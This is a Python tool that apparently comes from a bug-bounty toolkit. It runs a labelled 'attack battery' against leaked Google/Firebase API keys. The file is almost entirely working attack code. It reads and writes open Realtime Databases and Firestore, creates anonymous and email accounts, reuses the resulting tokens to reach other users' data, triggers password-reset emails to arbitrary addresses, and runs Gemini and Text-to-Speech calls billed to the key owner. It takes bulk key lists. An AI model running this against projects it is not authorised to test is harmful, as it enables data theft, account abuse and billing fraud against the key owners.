#!/usr/bin/env python3
"""firevault_keycheck.py — Google/Firebase API key attack battery.

Runs the full attack battery (A–M) from the google-api-key-abuse skill against one or
more AIza... keys: project identification, RTDB open read/write, anonymous +
email/password signup, authenticated escalation with the minted idToken, Firestore
access, sendOobCode triggers, signInWithIdp probe, Remote Config fetch, and Gemini /
Text-to-Speech billing probes. Prints a JSON report to stdout and classifies risk
per attack using the skill's severity map.

Derived from FireVault by ro-fes (https://github.com/ro-fes/FireVault, MIT).
Adapted for bb-huge: plain stdout, test selection, rate limiting, JSON output.

Safety: the RTDB/Firestore write tests use fresh `bb_test_<ts>` nodes and delete them
immediately; one sendOobCode email maximum per request type; no bulk data dumps —
response samples are truncated. Keep total traffic under 10 req/s per project.

Usage:
  python3 firevault_keycheck.py -k AIza...                    # full battery
  python3 firevault_keycheck.py -k AIza... --rtdb-url https://x-default-rtdb.firebaseio.com
  python3 firevault_keycheck.py -k AIza... --app-id 1:123:android:abc --tests A,D,K
  python3 firevault_keycheck.py -f keys.txt --out report.json --delay 1.0
"""

from __future__ import annotations

import argparse
import json
import re
import sys
import time
import uuid
from datetime import datetime, timezone

try:
    import requests
except ImportError:
    sys.exit("missing dependency: pip3 install requests")

KEY_RE = re.compile(r"AIza[0-9A-Za-z\-_]{35}")
UA = "bb-huge-firevault-keycheck/1.0"


class Battery:
    def __init__(self, timeout: float = 20.0, delay: float = 0.5):
        self.s = requests.Session()
        self.s.headers["User-Agent"] = UA
        self.timeout = timeout
        self.delay = delay
        self._last = 0.0

    def _throttle(self):
        gap = time.time() - self._last
        if gap < self.delay:
            time.sleep(self.delay - gap)
        self._last = time.time()

    def _req(self, method: str, url: str, **kw):
        self._throttle()
        kw.setdefault("timeout", self.timeout)
        try:
            return self.s.request(method, url, **kw)
        except requests.RequestException as exc:
            return {"error": str(exc)}

    @staticmethod
    def _is_err(resp) -> bool:
        return isinstance(resp, dict)

    @staticmethod
    def _err_message(resp) -> str:
        try:
            return resp.json().get("error", {}).get("message", "") if not isinstance(resp, dict) else ""
        except Exception:
            return ""

    # --- A -----------------------------------------------------------------
    def project_identification(self, key: str) -> dict:
        """Resolve projectId / displayName / authorizedDomains for the key."""
        url = "https://identitytoolkit.googleapis.com/v3/relyingparty/getProjectConfig"
        r = self._req("GET", url, params={"key": key})
        if self._is_err(r):
            return {"attack": "A", "success": False, "error": r["error"], "risk": "LOW"}
        if r.status_code == 200:
            data = r.json()
            return {
                "attack": "A", "success": True, "risk": "LOW",
                "project_id": data.get("projectId"),
                "project_display_name": data.get("projectDisplayName"),
                "authorized_domains": data.get("authorizedDomains", [])[:10],
            }
        return {"attack": "A", "success": False, "error": f"HTTP {r.status_code} {self._err_message(r)}",
                "risk": "LOW"}

    # --- B/C ---------------------------------------------------------------
    def rtdb_read(self, rtdb_url: str) -> dict:
        url = rtdb_url.rstrip("/") + "/.json"
        r = self._req("GET", url)
        if self._is_err(r):
            return {"attack": "B", "success": False, "error": r["error"], "risk": "CRITICAL"}
        if r.status_code == 200:
            return {"attack": "B", "success": True, "risk": "CRITICAL", "url": url,
                    "vulnerability": "Open Firebase Realtime Database READ",
                    "data_sample": r.text[:400]}
        return {"attack": "B", "success": False, "error": f"HTTP {r.status_code}",
                "secured": r.status_code in (401, 403)}

    def rtdb_write(self, rtdb_url: str) -> dict:
        node = f"bb_test_{int(time.time())}"
        url = f"{rtdb_url.rstrip('/')}/{node}.json"
        body = {"test": True, "ts": int(time.time()), "note": "bb-huge security test"}
        r = self._req("PUT", url, json=body)
        if self._is_err(r):
            return {"attack": "C", "success": False, "error": r["error"], "risk": "CRITICAL"}
        if r.status_code == 200:
            self._req("DELETE", url)  # cleanup in the same session
            return {"attack": "C", "success": True, "risk": "CRITICAL", "url": url,
                    "vulnerability": "Open Firebase Realtime Database WRITE",
                    "cleanup": "test node deleted"}
        return {"attack": "C", "success": False, "error": f"HTTP {r.status_code}",
                "secured": r.status_code in (401, 403)}

    # --- D/E ---------------------------------------------------------------
    def signup_anonymous(self, key: str) -> dict:
        url = "https://identitytoolkit.googleapis.com/v1/accounts:signUp"
        r = self._req("POST", url, params={"key": key}, json={"returnSecureToken": True})
        if self._is_err(r):
            return {"attack": "D", "success": False, "error": r["error"], "risk": "HIGH"}
        if r.status_code == 200:
            d = r.json()
            return {"attack": "D", "success": True, "risk": "HIGH",
                    "vulnerability": "Anonymous signup enabled",
                    "localId": d.get("localId"), "idToken": d.get("idToken"),
                    "refreshToken": d.get("refreshToken"), "expiresIn": d.get("expiresIn")}
        return {"attack": "D", "success": False, "error": f"HTTP {r.status_code} {self._err_message(r)}",
                "secured": "OPERATION_NOT_ALLOWED" in self._err_message(r)}

    def signup_email(self, key: str) -> dict:
        url = "https://identitytoolkit.googleapis.com/v1/accounts:signUp"
        email = f"{uuid.uuid4().hex[:10]}@gmail.com"
        r = self._req("POST", url, params={"key": key},
                      json={"email": email, "password": "TestPassword123!",
                            "returnSecureToken": True})
        if self._is_err(r):
            return {"attack": "E", "success": False, "error": r["error"], "risk": "HIGH"}
        if r.status_code == 200:
            d = r.json()
            return {"attack": "E", "success": True, "risk": "HIGH",
                    "vulnerability": "Email/password signup enabled without verification gate",
                    "email": email, "localId": d.get("localId"), "idToken": d.get("idToken")}
        return {"attack": "E", "success": False, "error": f"HTTP {r.status_code} {self._err_message(r)}",
                "secured": "OPERATION_NOT_ALLOWED" in self._err_message(r)}

    # --- F/G ---------------------------------------------------------------
    def escalate_token(self, rtdb_url: str | None, id_token: str, project_id: str | None) -> list[dict]:
        """What can a minted idToken reach beyond its own record?"""
        out = []
        if rtdb_url:
            url = f"{rtdb_url.rstrip('/')}/.json?auth={id_token}"
            r = self._req("GET", url)
            if not self._is_err(r) and r.status_code == 200:
                out.append({"attack": "F", "success": True, "risk": "CRITICAL", "surface": "rtdb",
                            "vulnerability": "RTDB readable with minted anonymous idToken",
                            "data_sample": r.text[:400]})
        if project_id:
            url = (f"https://firestore.googleapis.com/v1/projects/{project_id}"
                   "/databases/(default)/documents/users")
            r = self._req("GET", url, headers={"Authorization": f"Bearer {id_token}"})
            if not self._is_err(r) and r.status_code == 200:
                docs = r.json().get("documents", [])
                out.append({"attack": "F", "success": True, "risk": "CRITICAL", "surface": "firestore",
                            "vulnerability": "Firestore readable with minted idToken",
                            "documents": len(docs), "data_sample": r.text[:400]})
        return out

    def firestore_open(self, project_id: str, key: str) -> dict:
        base = (f"https://firestore.googleapis.com/v1/projects/{project_id}"
                "/databases/(default)/documents/users")
        r = self._req("GET", base, params={"key": key})
        if self._is_err(r):
            return {"attack": "G", "success": False, "error": r["error"], "risk": "CRITICAL"}
        if r.status_code == 200:
            docs = r.json().get("documents", [])
            return {"attack": "G", "success": True, "risk": "CRITICAL",
                    "vulnerability": "Open Firestore READ", "documents": len(docs),
                    "data_sample": r.text[:400]}
        return {"attack": "G", "success": False, "error": f"HTTP {r.status_code}",
                "secured": r.status_code == 403}

    # --- H/I ---------------------------------------------------------------
    def password_reset(self, key: str, email: str) -> dict:
        url = "https://identitytoolkit.googleapis.com/v1/accounts:sendOobCode"
        r = self._req("POST", url, params={"key": key},
                      json={"requestType": "PASSWORD_RESET", "email": email})
        if self._is_err(r):
            return {"attack": "H", "success": False, "error": r["error"], "risk": "MEDIUM"}
        msg = self._err_message(r)
        if r.status_code == 200:
            return {"attack": "H", "success": True, "risk": "MEDIUM", "email": email,
                    "vulnerability": "Password reset emails triggerable for arbitrary addresses"}
        return {"attack": "H", "success": False, "error": f"HTTP {r.status_code} {msg}",
                "enumeration_oracle": "EMAIL_NOT_FOUND" in msg}

    def verify_email(self, key: str, id_token: str) -> dict:
        url = "https://identitytoolkit.googleapis.com/v1/accounts:sendOobCode"
        r = self._req("POST", url, params={"key": key},
                      json={"requestType": "VERIFY_EMAIL", "idToken": id_token})
        if self._is_err(r):
            return {"attack": "I", "success": False, "error": r["error"], "risk": "MEDIUM"}
        return {"attack": "I", "success": r.status_code == 200,
                "error": None if r.status_code == 200 else f"HTTP {r.status_code}",
                "risk": "MEDIUM"}

    # --- J -----------------------------------------------------------------
    def idp_probe(self, key: str) -> dict:
        url = "https://identitytoolkit.googleapis.com/v1/accounts:signInWithIdp"
        r = self._req("POST", url, params={"key": key},
                      json={"postBody": "id_token=INVALID_TEST_TOKEN&providerId=google.com",
                            "requestUri": "http://localhost",
                            "returnIdpCredential": True, "returnSecureToken": True})
        if self._is_err(r):
            return {"attack": "J", "success": False, "error": r["error"], "risk": "LOW"}
        msg = self._err_message(r)
        if r.status_code == 200:
            return {"attack": "J", "success": True, "risk": "HIGH",
                    "vulnerability": "signInWithIdp accepted an INVALID id_token"}
        return {"attack": "J", "success": False, "error": f"HTTP {r.status_code} {msg}",
                "secured": "INVALID_IDP_RESPONSE" in msg}

    # --- K -----------------------------------------------------------------
    def remote_config(self, key: str, app_id: str) -> dict:
        try:
            project_number = app_id.split(":")[1]
        except IndexError:
            return {"attack": "K", "success": False, "error": "invalid app id", "risk": "MEDIUM"}
        url = (f"https://firebaseremoteconfig.googleapis.com/v1/projects/{project_number}"
               "/namespaces/firebase:fetch")
        r = self._req("POST", url, params={"key": key},
                      json={"appId": app_id, "appInstanceId": "required_but_unused_value"})
        if self._is_err(r):
            return {"attack": "K", "success": False, "error": r["error"], "risk": "MEDIUM"}
        if r.status_code == 200:
            state = r.json().get("state", "UNKNOWN")
            hit = state != "NO_TEMPLATE"
            return {"attack": "K", "success": hit, "risk": "MEDIUM" if hit else "LOW",
                    "vulnerability": "Firebase Remote Config accessible" if hit else None,
                    "state": state, "data_sample": r.text[:400] if hit else None}
        return {"attack": "K", "success": False, "error": f"HTTP {r.status_code}", "risk": "MEDIUM"}

    # --- L/M ---------------------------------------------------------------
    def gemini(self, key: str) -> dict:
        url = ("https://generativelanguage.googleapis.com/v1beta/models/"
               "gemini-2.0-flash:generateContent")
        r = self._req("POST", url, params={"key": key},
                      json={"contents": [{"parts": [{"text": "Explain how AI works in a few words"}]}]})
        if self._is_err(r):
            return {"attack": "L", "success": False, "error": r["error"], "risk": "HIGH"}
        if r.status_code == 200:
            text = ""
            try:
                text = r.json()["candidates"][0]["content"]["parts"][0]["text"]
            except (KeyError, IndexError):
                pass
            return {"attack": "L", "success": True, "risk": "HIGH",
                    "vulnerability": "Gemini AI generation on victim billing",
                    "generated_sample": text[:200]}
        return {"attack": "L", "success": False, "error": f"HTTP {r.status_code}", "risk": "HIGH"}

    def tts(self, key: str) -> dict:
        url = "https://texttospeech.googleapis.com/v1beta1/text:synthesize"
        r = self._req("POST", url, params={"key": key},
                      json={"input": {"text": "Security test - API key analysis complete."},
                            "voice": {"languageCode": "en-US", "name": "en-US-Wavenet-D"},
                            "audioConfig": {"audioEncoding": "MP3"}})
        if self._is_err(r):
            return {"attack": "M", "success": False, "error": r["error"], "risk": "MEDIUM"}
        if r.status_code == 200:
            audio = r.json().get("audioContent", "")
            return {"attack": "M", "success": bool(audio), "risk": "MEDIUM",
                    "vulnerability": "Text-to-Speech on victim billing",
                    "audio_b64_len": len(audio)}
        return {"attack": "M", "success": False, "error": f"HTTP {r.status_code}", "risk": "MEDIUM"}

    # --- orchestration -----------------------------------------------------
    def run(self, key: str, rtdb_url: str | None, app_id: str | None,
            selected: set[str] | None = None) -> dict:
        def want(x: str) -> bool:
            return selected is None or x in selected

        report: dict = {
            "key_fingerprint": f"{key[:6]}...{key[-4:]}",
            "tested_at": datetime.now(timezone.utc).isoformat(),
            "results": [],
        }

        # A first — everything keys off project identity
        a = self.project_identification(key)
        report["results"].append(a)
        project_id = a.get("project_id")

        if rtdb_url is None and project_id:
            for host in (f"https://{project_id}-default-rtdb.firebaseio.com",
                         f"https://{project_id}.firebaseio.com"):
                probe = self._req("GET", host.rstrip("/") + "/.json")
                if not self._is_err(probe) and probe.status_code != 404:
                    rtdb_url = host
                    break

        if rtdb_url and want("B"):
            report["results"].append(self.rtdb_read(rtdb_url))
        if rtdb_url and want("C"):
            report["results"].append(self.rtdb_write(rtdb_url))

        token = None
        if want("D"):
            d = self.signup_anonymous(key)
            report["results"].append(d)
            token = d.get("idToken")
        if want("E"):
            e = self.signup_email(key)
            report["results"].append(e)
            token = token or e.get("idToken")
        if want("F") and token:
            report["results"].extend(self.escalate_token(rtdb_url, token, project_id))
        if want("G") and project_id:
            report["results"].append(self.firestore_open(project_id, key))
        if want("H"):
            report["results"].append(self.password_reset(key, "bb-huge-probe@outlook.com"))
        if want("I") and token:
            report["results"].append(self.verify_email(key, token))
        if want("J"):
            report["results"].append(self.idp_probe(key))
        if want("K") and app_id:
            report["results"].append(self.remote_config(key, app_id))
        if want("L"):
            report["results"].append(self.gemini(key))
        if want("M"):
            report["results"].append(self.tts(key))

        order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3}
        hits = [r for r in report["results"] if r.get("success")]
        report["summary"] = {
            "attacks_run": len(report["results"]),
            "confirmed": [r["attack"] for r in hits],
            "overall_risk": min((r["risk"] for r in hits), key=lambda x: order[x], default="LOW"),
        }
        return report


def main() -> None:
    p = argparse.ArgumentParser(description=__doc__,
                                formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("-k", "--key", nargs="+", help="AIza... key(s) to test")
    p.add_argument("-f", "--file", help="file with one key per line")
    p.add_argument("--rtdb-url", help="Realtime Database URL (else derived from project id)")
    p.add_argument("--app-id", help="Firebase app id 1:<num>:<platform>:<hash> (enables attack K)")
    p.add_argument("--tests", help="comma-separated attack ids to run, e.g. A,B,D (default: all)")
    p.add_argument("--delay", type=float, default=0.5, help="seconds between requests (default 0.5)")
    p.add_argument("--timeout", type=float, default=20.0, help="per-request timeout (default 20)")
    p.add_argument("--out", help="also write the JSON report to this file")
    args = p.parse_args()

    keys = list(args.key or [])
    if args.file:
        for line in open(args.file, encoding="utf-8"):
            for match in KEY_RE.findall(line):
                keys.append(match)
    keys = list(dict.fromkeys(keys))
    if not keys:
        p.error("no keys: pass -k AIza... or -f keys.txt")
    bad = [k for k in keys if not KEY_RE.fullmatch(k)]
    if bad:
        print(f"[!] skipping {len(bad)} malformed key(s); expected AIza + 35 chars", file=sys.stderr)
        keys = [k for k in keys if KEY_RE.fullmatch(k)]

    selected = {t.strip().upper() for t in args.tests.split(",")} if args.tests else None
    battery = Battery(timeout=args.timeout, delay=args.delay)
    reports = [battery.run(k, args.rtdb_url, args.app_id, selected) for k in keys]

    payload = json.dumps(reports, indent=2)
    print(payload)
    if args.out:
        with open(args.out, "w", encoding="utf-8") as fh:
            fh.write(payload)
        print(f"[+] report saved to {args.out}", file=sys.stderr)
    for r in reports:
        s = r["summary"]
        print(f"[*] {r['key_fingerprint']}: risk={s['overall_risk']} "
              f"confirmed={','.join(s['confirmed']) or 'none'}", file=sys.stderr)


if __name__ == "__main__":
    main()
